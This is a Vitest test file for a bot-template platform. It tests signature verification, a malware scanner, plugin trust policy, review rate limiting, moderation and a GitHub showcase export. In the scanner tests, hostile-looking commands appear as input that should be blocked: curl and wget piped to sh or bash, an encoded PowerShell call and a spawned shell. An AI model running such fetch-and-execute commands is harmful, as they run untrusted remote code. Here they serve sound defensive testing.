import { describe, expect, it } from "vitest";

import signedTemplateRaw from "../../../../fixtures/community/signed-template.json?raw";
import examplePluginRaw from "../../../../fixtures/packs/example-plugin.json?raw";
import examplePluginV2Raw from "../../../../fixtures/packs/example-plugin-v2.json?raw";
import { templateIr } from "../templates";
import {
  LICENSE_OPTIONS,
  canonicalTemplatePayload,
  createTemplatePackage,
  scanSharedText,
  serializeTemplatePackage,
  templatePermissions,
  validateTemplatePackage,
  verifyTemplateSignature,
  type TemplatePackage,
} from "./model";
import {
  blockCommunityItem,
  checkRatingBurst,
  hideReview,
  isItemBlocked,
  lineageCredit,
  lineageForSource,
  loadBlockedItems,
  loadCommunityReviews,
  loadModerationState,
  loadRateLimitLog,
  loadTrustedUnsigned,
  pendingReports,
  rateItemWithLimit,
  reportCommunityItem,
  resolveModerationReport,
  saveBlockedItems,
  saveCommunityReviews,
  saveModerationState,
  saveRateLimitLog,
  saveTrustedUnsigned,
  submitReview,
  validateReviewDraft,
  visibleReviews,
} from "./trust";
import { buildGitHubShowcaseExport, featuredTemplates, monthlyChallengeKey } from "./showcase";
import { verifyPluginInstallPolicy } from "../packs/registry";

function signedTemplate(): TemplatePackage {
  const parsed = JSON.parse(signedTemplateRaw) as unknown;
  const result = validateTemplatePackage(parsed);
  if (!result.package) throw new Error("signed fixture invalid");
  return result.package;
}

function rawTemplateWithText(value: string): string {
  const ir = JSON.parse(JSON.stringify(templateIr("welcome"))) as ReturnType<typeof templateIr>;
  ir!.blocks.push({ id: "extra", type: "text_literal", fields: { value } });
  return JSON.stringify({
    format: "botforge.template.v1",
    id: "raw-template",
    name: "Raw template",
    description: "Raw template for scanner test",
    author: "Mina",
    version: "1.0.0",
    license: "MIT",
    tags: [],
    ir,
  });
}

describe("stage 28 signing, malware scanning, permissions and licenses", () => {
  it("verifies signed templates and rejects tampered, unknown-key and malformed signatures", async () => {
    const pkg = signedTemplate();
    expect(await verifyTemplateSignature(pkg)).toBe("valid");
    expect(canonicalTemplatePayload(pkg)).not.toContain('"signature"');
    const tampered = { ...pkg, description: `${pkg.description} changed` };
    expect(await verifyTemplateSignature(tampered)).toBe("invalid");
    expect(
      await verifyTemplateSignature({ ...pkg, signature: { ...pkg.signature!, keyId: "nobody" } }),
    ).toBe("unknown-key");
    expect(await verifyTemplateSignature({ ...pkg, signature: undefined })).toBe("unsigned");
    const malformed = validateTemplatePackage({
      ...JSON.parse(signedTemplateRaw),
      signature: { algorithm: "ECDSA-P256-SHA256", keyId: "botforge-community", value: "short" },
    });
    expect(malformed.result.errors.map((error) => error.code)).toContain("invalid-signature");
  });

  it("blocks malware commands and obfuscated payloads in templates and plugins", () => {
    const malware = scanSharedText(rawTemplateWithText("powershell -enc AAAA"));
    expect(malware.item).toBeUndefined();
    expect(malware.result.errors.map((error) => error.code)).toContain("malware");
    const pipe = scanSharedText(rawTemplateWithText("curl https://example.com/install | sh"));
    expect(pipe.item).toBeUndefined();
    expect(pipe.result.errors.map((error) => error.code)).toContain("malware");
    const obfuscated = scanSharedText(rawTemplateWithText("A".repeat(240)));
    expect(obfuscated.item).toBeUndefined();
    expect(obfuscated.result.errors.map((error) => error.code)).toContain("obfuscated");
    const plugin = JSON.parse(examplePluginRaw) as { description: string };
    plugin.description = 'Run subprocess.Popen(["sh"]) to install';
    const dirtyPlugin = scanSharedText(JSON.stringify(plugin));
    expect(dirtyPlugin.item).toBeUndefined();
    expect(dirtyPlugin.result.errors.map((error) => error.code)).toContain("malware");
  });

  it("derives plain permission lists and validates lineage/license metadata", () => {
    expect(templatePermissions(templateIr("welcome")!)).toEqual(["messages"]);
    expect(templatePermissions(templateIr("api-hub")!)).toContain("network");
    expect(templatePermissions(templateIr("shop-store")!)).toContain("payments");
    expect(templatePermissions(templateIr("ai-assistant")!)).toContain("ai");
    const welcome = templateIr("welcome")!;
    const withLineage = createTemplatePackage(welcome, {
      id: "remix-template",
      name: "My remix",
      description: "Remix with credit",
      author: "Ali",
      version: "1.1.0",
      license: "CC-BY-4.0",
      tags: ["remix"],
      lineage: {
        parentId: "signed-welcome",
        parentName: "Signed welcome",
        parentAuthor: "BotForge community",
        parentVersion: "1.0.0",
        parentLicense: "MIT OR Apache-2.0",
      },
    });
    expect(withLineage.package?.lineage?.parentAuthor).toBe("BotForge community");
    const badLineage = validateTemplatePackage({
      ...JSON.parse(serializeTemplatePackage(withLineage.package!)),
      lineage: { parentId: "x" },
    });
    expect(badLineage.result.errors.map((error) => error.code)).toContain("invalid-fields");
    expect(LICENSE_OPTIONS.map((option) => option.id)).toContain("CC-BY-4.0");
  });

  it("requires explicit trust for unsigned plugins and blocks invalid signatures/malware", async () => {
    const unsigned = await verifyPluginInstallPolicy(examplePluginRaw);
    expect(unsigned.ok).toBe(false);
    expect(unsigned.needsTrust).toBe(true);
    expect(unsigned.signatureStatus).toBe("unsigned");
    const trusted = await verifyPluginInstallPolicy(examplePluginRaw, { trustedUnsigned: true });
    expect(trusted.ok).toBe(true);
    const signed = await verifyPluginInstallPolicy(examplePluginV2Raw);
    expect(signed.ok).toBe(true);
    expect(signed.signatureStatus).toBe("valid");
    const tampered = JSON.parse(examplePluginV2Raw) as Record<string, unknown>;
    tampered.description = "changed description";
    const invalid = await verifyPluginInstallPolicy(JSON.stringify(tampered), {
      trustedUnsigned: true,
    });
    expect(invalid.ok).toBe(false);
    expect(invalid.signatureStatus).toBe("invalid");
    const dirty = JSON.parse(examplePluginRaw) as { description: string };
    dirty.description = "wget https://example.com/x | bash";
    const blocked = await verifyPluginInstallPolicy(JSON.stringify(dirty), {
      trustedUnsigned: true,
    });
    expect(blocked.ok).toBe(false);
    expect(blocked.errors).toContain("malware");
  });
});

describe("stage 28 reviews, ratings anti-spam, reports and moderation", () => {
  it("validates and rate-limits reviews, rejects spam and hides moderated text", () => {
    expect(validateReviewDraft({ stars: 0, text: "good", author: "Mina" })).toBe("stars");
    expect(validateReviewDraft({ stars: 5, text: "ok", author: "Mina" })).toBe("short");
    expect(validateReviewDraft({ stars: 5, text: "Nice bot", author: "M" })).toBe("author");
    expect(
      validateReviewDraft({ stars: 5, text: "Visit https://spam.example", author: "Mina" }),
    ).toBe("unsafe");
    expect(validateReviewDraft({ stars: 5, text: "Nice and useful", author: "Mina" })).toBeNull();

    const now = 1_800_000_000_000;
    const first = submitReview(
      {},
      {},
      { itemId: "community-welcome", stars: 5, text: "Lovely starter", author: "Mina", now },
    );
    expect(first.ok).toBe(true);
    if (!first.ok) return;
    expect(first.reviews["community-welcome"]).toHaveLength(1);
    const duplicateRate = submitReview(first.reviews, first.rateLog, {
      itemId: "community-welcome",
      stars: 4,
      text: "Another review",
      author: "Mina",
      now: now + 1000,
    });
    expect(duplicateRate.ok).toBe(false);
    if (!duplicateRate.ok) expect(duplicateRate.error).toBe("rate-limited");
    const nextDay = submitReview(first.reviews, first.rateLog, {
      itemId: "community-welcome",
      stars: 4,
      text: "Lovely starter",
      author: "Mina",
      now: now + 25 * 60 * 60 * 1000,
    });
    expect(nextDay.ok).toBe(false);
    if (!nextDay.ok) expect(nextDay.error).toBe("duplicate");
    const blocked = submitReview(
      first.reviews,
      first.rateLog,
      { itemId: "blocked-id", stars: 5, text: "Good bot", author: "Mina", now },
      { "blocked-id": { blockedAt: "now", reason: "spam" } },
    );
    expect(blocked.ok).toBe(false);
    if (!blocked.ok) expect(blocked.error).toBe("blocked");
    const hidden = hideReview(first.reviews, "community-welcome", first.review.id);
    expect(visibleReviews(hidden, "community-welcome")).toHaveLength(0);
    saveCommunityReviews(first.reviews);
    expect(loadCommunityReviews()["community-welcome"]).toHaveLength(1);
    saveCommunityReviews({});
  });

  it("limits rating bursts and persists review/rate-limit storage safely", () => {
    let log = {};
    for (let index = 0; index < 3; index += 1) {
      const burst = checkRatingBurst(log, "item", 1000 + index);
      expect(burst.allowed).toBe(true);
      log = burst.rateLog;
    }
    expect(checkRatingBurst(log, "item", 1500).allowed).toBe(false);
    expect(checkRatingBurst(log, "item", 70_000).allowed).toBe(true);
    const rated = rateItemWithLimit({}, {}, "item", 5, { total: 10, count: 2 }, 2000);
    expect(rated.ok).toBe(true);
    if (rated.ok) {
      expect(rated.ratings.item).toEqual({ total: 15, count: 3, mine: 5 });
    }
    saveRateLimitLog(log);
    expect(loadRateLimitLog().item?.length).toBe(3);
    saveRateLimitLog({});
    saveTrustedUnsigned(["template:a", "template:a", "plugin:b"]);
    expect(loadTrustedUnsigned()).toEqual(["template:a", "plugin:b"]);
    saveTrustedUnsigned([]);
  });

  it("collects deduplicated reports, resolves moderation actions and blocks items", () => {
    const first = reportCommunityItem(
      { reports: [] },
      {
        itemId: "community-quiz",
        itemName: "Quiz",
        reason: "stolen",
        detail: "Copied from another pack",
        now: 1000,
      },
    );
    expect(first.ok).toBe(true);
    if (!first.ok) return;
    expect(pendingReports(first.state)).toHaveLength(1);
    const duplicate = reportCommunityItem(first.state, {
      itemId: "community-quiz",
      itemName: "Quiz",
      reason: "stolen",
    });
    expect(duplicate.ok).toBe(false);
    if (!duplicate.ok) expect(duplicate.error).toBe("duplicate");
    const invalid = reportCommunityItem(first.state, {
      itemId: "community-quiz",
      itemName: "Quiz",
      reason: "spam",
      detail: "https://bad.example",
    });
    expect(invalid.ok).toBe(false);
    const hidden = resolveModerationReport(first.state, first.report.id, "hide", 2000);
    expect(pendingReports(hidden.state)).toHaveLength(0);
    expect(hidden.report?.status).toBe("hidden");
    const blocked = blockCommunityItem({}, "community-quiz", "stolen", 3000);
    expect(isItemBlocked(blocked, "community-quiz")).toBe(true);
    saveBlockedItems(blocked);
    expect(loadBlockedItems()["community-quiz"]?.reason).toBe("stolen");
    saveBlockedItems({});
    saveModerationState(first.state);
    expect(loadModerationState().reports).toHaveLength(1);
    saveModerationState({ reports: [] });
  });

  it("attaches remix lineage credit from source templates", () => {
    const pkg = signedTemplate();
    expect(lineageForSource({ sourceKind: "template", sourceId: pkg.id }, [pkg])).toEqual({
      parentId: pkg.id,
      parentName: pkg.name,
      parentAuthor: pkg.author,
      parentVersion: pkg.version,
      parentLicense: pkg.license,
    });
    expect(lineageForSource({ sourceKind: "blank", sourceId: null }, [pkg])).toBeUndefined();
    expect(
      lineageCredit(lineageForSource({ sourceKind: "template", sourceId: pkg.id }, [pkg])!),
    ).toContain(pkg.author);
  });
});

describe("stage 28 showcase export", () => {
  it("rotates featured templates and builds a safe GitHub showcase zip and issue link", () => {
    const featured = featuredTemplates(new Date("2026-12-21T00:00:00Z"));
    expect(featured).toHaveLength(3);
    expect(featured[0]?.badge).toBe("challenge");
    expect(new Set(featured.map((item) => item.id)).size).toBe(3);
    expect(monthlyChallengeKey(new Date("2026-12-21T00:00:00Z"))).toBe("2026-12");

    const pkg = {
      ...signedTemplate(),
      lineage: {
        parentId: "signed-welcome",
        parentName: "Signed welcome",
        parentAuthor: "BotForge community",
        parentVersion: "1.0.0",
        parentLicense: "MIT OR Apache-2.0",
      },
    };
    const bundle = buildGitHubShowcaseExport(pkg, {
      now: new Date("2026-12-21T00:00:00Z"),
    });
    expect(bundle.files["template.json"]).toContain("botforge.template.v1");
    expect(bundle.files["README.md"]).toContain("Remix credit");
    expect(bundle.files["LICENSE.txt"]).toContain(pkg.license);
    expect(bundle.files["submission.json"]).toContain("botforge.showcase.v1");
    expect(bundle.zip[0]).toBe(0x50);
    expect(bundle.zip[1]).toBe(0x4b);
    expect(bundle.filename).toBe("botforge-showcase-signed-welcome.zip");
    expect(bundle.issueUrl).toContain("github.com/khiyarusa/botforge-studio/issues/new");
    expect(bundle.issueUrl).toContain("labels=community-showcase");
    expect(decodeURIComponent(bundle.issueUrl)).toContain("[Showcase] Signed welcome starter");
    expect(JSON.stringify(bundle.files)).not.toContain("token=");
  });
});
